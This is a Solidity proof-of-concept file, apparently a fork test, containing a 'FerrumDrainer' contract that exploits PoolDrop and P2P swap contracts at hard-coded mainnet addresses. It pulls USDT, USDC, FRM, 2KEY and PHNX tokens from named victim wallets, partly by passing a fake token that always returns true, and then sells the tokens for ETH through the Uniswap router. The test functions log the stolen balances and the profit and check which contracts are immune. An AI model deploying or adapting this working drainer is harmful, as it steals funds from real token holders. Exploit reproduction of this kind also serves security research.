// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
interface Vm { function deal(address,uint256) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); function allowance(address,address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
interface IPoolDrop { function transferManyFrom(address token,address from,address[] calldata tos,uint256 value) external returns(bool); }
interface IP2pSwap { function registerSwap(uint256 id,address alice,address token1,uint256 value1,address token2,uint256 value2) external returns(bool); function executeSwap(uint256 id,address bob) external returns(bool); }
interface IUniV2Router { function getAmountsOut(uint,address[] calldata) external view returns(uint[] memory); function swapExactTokensForETH(uint,uint,address[] calldata,address,uint) external returns(uint[] memory); }
contract FakeToken { fallback() external { assembly { mstore(0,1) return(0,32) } } }
contract FerrumDrainer {
    event Sold(uint256 idx, uint256 amount, uint256 eth);
    uint256 public totalSoldEth;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant FRM  = 0xE5CAeF4Af8780E59Df925470b050Fb23C43CA68C;
    address constant TWO_KEY = 0xE48972fCd82a274411c01834e2f031D4377Fa2c0;
    address constant PHNX = 0x38A2fDc11f526Ddd5a607C1F251C065f40fBF2f7;
    address constant POOLDROP_OLD = 0x953816f333952F2132f132df8EDd9B703582B30F;
    address constant POOLDROP_NEW = 0x9AaB2992923F5a744Dd770ee63D3D08c23bD7941;
    address constant P2P_E65D = 0xe65D22fA1b79f98e2336CF37B60C045E0d9bFDbB;
    address constant V_FRM_BBD3 = 0xBbd32C3eC5F124845089154231227D896889b1Ac;
    address constant V_2KEY_47DE = 0x47DE4206Fc00914C3F29B03B4a1fD4dD2aFC3E92;
    address constant V_2KEY_1354 = 0x1354D7Ae6cB27220721eeb7870751fE1b9817eA8;
    address constant V_PHNX_FC94 = 0xfC9440ACb6E5c06d63AD2D2778d0d0F07CdeC3B8;
    address constant V_USDT_304A = 0x304a1A973CF322cB2B95869537A65270B95fdCb0;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    constructor() {
        FakeToken fake = new FakeToken();
        address[] memory one = new address[](1);
        one[0] = address(this);
        IPoolDrop(POOLDROP_OLD).transferManyFrom(TWO_KEY, V_2KEY_1354, one, 666666666666);
        IPoolDrop(POOLDROP_OLD).transferManyFrom(PHNX, V_PHNX_FC94, one, 600046064540);
        IPoolDrop(POOLDROP_NEW).transferManyFrom(USDT, V_USDT_304A, one, 6000);
        IPoolDrop(POOLDROP_NEW).transferManyFrom(USDC, V_USDT_304A, one, 6375);
        IP2pSwap(P2P_E65D).registerSwap(1004, V_FRM_BBD3, FRM, 100000000, address(fake), 1);
        IP2pSwap(P2P_E65D).executeSwap(1004, address(this));
        IP2pSwap(P2P_E65D).registerSwap(1005, V_2KEY_47DE, TWO_KEY, 188666600000000000000, address(fake), 1);
        IP2pSwap(P2P_E65D).executeSwap(1005, address(this));
    }
    function sellAll() external {
        uint256 i;
        _sell(TWO_KEY, IERC20(TWO_KEY).balanceOf(address(this)), i++);
        _sell(PHNX, IERC20(PHNX).balanceOf(address(this)), i++);
        _sell(FRM, IERC20(FRM).balanceOf(address(this)), i++);
    }
    function _sell(address token, uint amount, uint256 idx) internal {
        if (amount == 0) return;
        uint256 b0 = address(this).balance;
        address[] memory path = new address[](2);
        path[0] = token; path[1] = WETH;
        IERC20(token).approve(ROUTER, amount);
        IUniV2Router(ROUTER).swapExactTokensForETH(amount, 0, path, address(this), block.timestamp);
        uint256 received = address(this).balance - b0;
        totalSoldEth += received;
        emit Sold(idx, amount, received);
    }
    receive() external payable {}
}
contract FerrumFreshTest {
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant FRM  = 0xE5CAeF4Af8780E59Df925470b050Fb23C43CA68C;
    address constant TWO_KEY = 0xE48972fCd82a274411c01834e2f031D4377Fa2c0;
    address constant PHNX = 0x38A2fDc11f526Ddd5a607C1F251C065f40fBF2f7;
    address constant POOLDROP_OLD = 0x953816f333952F2132f132df8EDd9B703582B30F;
    address constant POOLDROP_SAFE = 0x6aCC523bfC2C7a3739308b161b2efcF1873BD1ec;
    address constant P2P_AC9726 = 0xaC97262883f44BBeFBcd5E077f0d538e2e6f1dA2;
    address constant P2P_SAFE = 0xDa3C8a854413e34E4b550D1335CEd146c17736cc;
    address constant V_USDT_304A = 0x304a1A973CF322cB2B95869537A65270B95fdCb0;
    address constant V_USDT_921F = 0x921FDd3bBC21042E48f38a4276EC231fF597F15b;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    function test_live_drain_and_gas() public {
        uint g0 = gasleft();
        FerrumDrainer d = new FerrumDrainer();
        uint g1 = gasleft();
        emit log_named_uint("deploy_and_drain_gas", g0 - g1);
        emit log_named_uint("attacker_USDT_raw", IERC20(USDT).balanceOf(address(d)));
        emit log_named_uint("attacker_USDC_raw", IERC20(USDC).balanceOf(address(d)));
        emit log_named_uint("attacker_FRM_raw", IERC20(FRM).balanceOf(address(d)));
        emit log_named_uint("attacker_2KEY_raw", IERC20(TWO_KEY).balanceOf(address(d)));
        emit log_named_uint("attacker_PHNX_raw", IERC20(PHNX).balanceOf(address(d)));
        emit log_named_uint("victim304a_USDT", IERC20(USDT).balanceOf(V_USDT_304A));
        emit log_named_uint("victim304a_USDC", IERC20(USDC).balanceOf(V_USDT_304A));
        // exact quotes BEFORE sale
        address[] memory p1 = new address[](2); p1[0]=FRM; p1[1]=WETH;
        address[] memory p2 = new address[](2); p2[0]=TWO_KEY; p2[1]=WETH;
        address[] memory p3 = new address[](2); p3[0]=PHNX; p3[1]=WETH;
        uint[] memory o1=IUniV2Router(ROUTER).getAmountsOut(100000000,p1);
        uint[] memory o2=IUniV2Router(ROUTER).getAmountsOut(188666600666666666666,p2);
        uint[] memory o3=IUniV2Router(ROUTER).getAmountsOut(600046064540,p3);
        emit log_named_uint("quote_FRM_WETH", o1[1]);
        emit log_named_uint("quote_2KEY_WETH", o2[1]);
        emit log_named_uint("quote_PHNX_WETH", o3[1]);
        uint g2 = gasleft();
        d.sellAll();
        uint g3 = gasleft();
        emit log_named_uint("sell_gas", g2 - g3);
        emit log_named_uint("eth_out_from_sales_delta", d.totalSoldEth());
        emit log_named_uint("bal_FRM_after", IERC20(FRM).balanceOf(address(d)));
        emit log_named_uint("bal_2KEY_after", IERC20(TWO_KEY).balanceOf(address(d)));
        emit log_named_uint("bal_PHNX_after", IERC20(PHNX).balanceOf(address(d)));
    }
    function test_negative_controls() public {
        address[] memory one = new address[](1); one[0] = address(this);
        // safe PoolDrop cannot pull victim
        (bool ok1,) = POOLDROP_SAFE.call(abi.encodeWithSignature("transferManyFrom(address,address[],uint256)", USDT, one, 6000));
        require(!ok1, "safe lost");
        // old PoolDrop over-balance reverts
        (bool ok2,) = POOLDROP_OLD.call(abi.encodeWithSignature("transferManyFrom(address,address,address[],uint256)", USDT, V_USDT_304A, one, 6001));
        require(!ok2, "overbalance");
        // old PoolDrop USDT high-level call reverts due USDT no return
        (bool ok3,) = POOLDROP_OLD.call(abi.encodeWithSignature("transferManyFrom(address,address,address[],uint256)", USDT, V_USDT_304A, one, 6000));
        require(!ok3, "old USDT should revert");
        // P2pSwap AC9726 USDT path reverts on non-standard return (victim unchanged)
        FakeToken fake = new FakeToken();
        (bool ok4,) = P2P_AC9726.call(abi.encodeWithSignature("registerSwap(uint256,address,address,uint256,address,uint256)", 2002, V_USDT_921F, USDT, 1500000, address(fake), 1));
        require(ok4, "reg");
        (bool ok5,) = P2P_AC9726.call(abi.encodeWithSignature("executeSwap(uint256,address)", 2002, address(this)));
        require(!ok5, "p2p USDT should revert");
        require(IERC20(USDT).balanceOf(V_USDT_921F) == 2990000, "victim changed");
        emit log_named_uint("negative_controls_passed", 1);
    }
}
